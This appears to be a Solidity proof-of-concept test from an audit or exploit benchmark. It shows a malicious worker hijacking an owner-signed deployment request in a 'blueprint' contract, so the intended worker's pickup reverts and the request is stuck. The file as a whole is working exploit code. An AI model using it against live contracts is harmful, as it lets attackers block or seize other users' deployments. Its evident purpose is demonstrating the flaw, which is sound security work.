// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L02_r1 is ExhibitHarness {
    bytes32 constant PROJ_A = keccak256("projA");
    bytes32 constant PROJ_B = keccak256("projB");
    string constant PROPOSAL = "base64ProposalData";
    string constant SERVER = "https://server.example";
    uint256 constant OWNER_PK = 0xA11CE;
    bytes4 constant SUBMIT_SEL = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function exploit() internal override {
        _impact("token_decimals", 18);

        address owner = vm.addr(OWNER_PK);
        address relayer = address(0xCAFE);
        address goodWorker = address(0x600D);
        address badWorker = address(0xBAD);

        _victim(owner);
        _victim(goodWorker);
        _attacker(badWorker);
        _protocol(address(blueprint));

        // Setup: owner creates project A + open deployment request
        bytes32 reqA = _createOpenRequest(owner, PROJ_A);

        // Probe before: legitimate worker picks up request A
        bytes memory dataBefore = abi.encodeWithSelector(SUBMIT_SEL, PROJ_A, reqA);
        vm.prank(goodWorker);
        bool okBefore = _probe("workerPickup", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: relayer submits owner-signed request for project B; bad worker grabs it
        bytes32 reqB = _submitSignedRequest(relayer, PROJ_B);
        vm.prank(badWorker);
        bool accepted = blueprint.submitDeploymentRequest(PROJ_B, reqB);
        assertTrue(accepted, "bad worker pickup failed");

        // Probe after: intended worker tries to pick up fresh request B -> reverts
        bytes memory dataAfter = abi.encodeWithSelector(SUBMIT_SEL, PROJ_B, reqB);
        vm.prank(goodWorker);
        bool okAfter = _probe("workerPickup", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");

        // Confirm request B is stuck in Pickup with the malicious worker
        (, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(worker, badWorker, "worker not badWorker");
    }

    function _createOpenRequest(address owner, bytes32 projectId) private returns (bytes32) {
        vm.prank(owner);
        return blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, SERVER);
    }

    function _submitSignedRequest(address relayer, bytes32 projectId) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(OWNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(projectId, PROPOSAL, SERVER, sig);
    }
}
